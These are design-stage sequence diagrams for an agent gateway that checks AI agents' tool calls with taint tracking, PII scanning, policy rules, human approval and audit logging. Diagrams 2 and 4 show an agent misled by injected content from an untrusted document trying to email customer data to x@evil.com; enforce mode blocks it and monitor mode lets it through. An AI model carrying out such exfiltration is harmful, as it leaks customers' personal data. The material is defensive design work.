# Stage 5 — Sequence Diagrams (runtime)

All diagrams show the same enforcement point: AGG sits between agent and tool. "No agent/tool changes" means only the endpoint/credential is repointed.

## 1. Benign tool call (enforce mode, allowed)

```mermaid
sequenceDiagram
    autonumber
    participant A as Agent (unchanged)
    participant G as AGG Proxy/PEP
    participant I as Identity+Registry
    participant S as Scanner+Taint
    participant P as Policy Engine
    participant T as Internal Tool
    participant L as Audit Log

    A->>G: MCP tools/call (get_customer, {id:"C123"})
    G->>I: resolve principal + tool descriptor
    I-->>G: principal, risk=read, schema
    G->>S: normalize + scan args
    S-->>G: no PII, no taint added
    G->>P: evaluate(mode=enforce)
    P-->>G: ALLOW, obligations=[log]
    G->>L: append(pre-call, hash-chain)
    G->>T: forward call (unchanged semantics)
    T-->>G: result
    G->>S: scan result metadata, update taint
    S-->>G: ok
    G->>L: append(post-call, result_meta)
    G-->>A: result
```

## 2. Blocked attack (tainted exfiltration attempt)

```mermaid
sequenceDiagram
    autonumber
    participant A as Agent (tricked by injected content)
    participant G as AGG Proxy/PEP
    participant S as Scanner+Taint
    participant P as Policy Engine
    participant T as Egress Tool (email/webhook)
    participant L as Audit Log

    Note over A,S: Earlier: agent read untrusted doc; session tainted=untrusted_source
    A->>G: tools/call (send_email, {to:"x@evil.com", body:"<customer data>"})
    G->>S: scan args
    S-->>G: findings=[pii.phone], taints=[untrusted_source, pii.phone]
    G->>P: evaluate(mode=enforce)
    P-->>G: DENY, reasons=[tainted_egress, pii_detected], policy=egress-v1
    G->>L: append(denied, args_redacted, reasons, hash)
    G-->>A: error {code:"POLICY_DENIED", reason:"tainted_egress", action:"request_approval_or_contact_owner"}
    Note over G,T: Tool is never called
```

## 3. Risky call requiring approval

```mermaid
sequenceDiagram
    autonumber
    participant A as Agent
    participant G as AGG
    participant P as Policy Engine
    participant Q as Approval Service
    participant H as Human Approver
    participant T as Payments Tool
    participant L as Audit Log

    A->>G: tools/call (refund_payment, {amount:1200, id:"P88"})
    G->>P: evaluate
    P-->>G: REQUIRE_APPROVAL, obligations=[step_up_auth, mask_pan, justify]
    G->>L: append(pending_approval)
    G->>Q: create request (redacted context, expires=10m)
    Q-->>H: approval prompt (tool, amount, reason, taint, requester)
    H-->>Q: APPROVE (step-up auth, justification)
    Q-->>G: signed approval token
    G->>P: re-check (policy/version still valid)
    G->>T: forward masked/approved call
    T-->>G: success
    G->>L: append(approved+executed, approver, justification, hash)
    G-->>A: result
```

Timeout path: `Q ->> G: EXPIRED` then `G ->> L: append(denied_timeout)` then `G -->> A: POLICY_DENIED(timeout)`.

## 4. Monitor-only (same call, no enforcement)

```mermaid
sequenceDiagram
    autonumber
    participant A as Agent
    participant G as AGG
    participant P as Policy Engine
    participant T as Tool
    participant L as Audit Log

    A->>G: tools/call (send_email, {to:"x@evil.com"...})
    G->>P: evaluate(mode=monitor)
    P-->>G: WOULD_DENY (simulated=true), reasons=[tainted_egress]
    G->>L: append(simulated_denial, full evidence)
    G->>T: forward call (monitor mode)
    T-->>G: result
    G->>L: append(post-call)
    G-->>A: result (unchanged)
    Note over G,L: No block. Evidence shows what enforce would have done.
```

## 5. Config/policy reload (safe path)

```mermaid
sequenceDiagram
    autonumber
    participant Admin as Security Engineer
    participant C as Config Loader
    participant V as Validator
    participant P as Policy Engine
    participant L as Audit Log

    Admin->>C: deploy signed policy bundle v1.4
    C->>V: schema + signature + lint + deny-by-default check
    alt valid
        V-->>C: ok
        C->>P: atomic swap to v1.4
        C->>L: append(policy_activated, v1.4, hash)
    else invalid
        V-->>C: errors
        C->>L: append(policy_rejected, errors)
        Note over P: keep last-known-good
    end
```
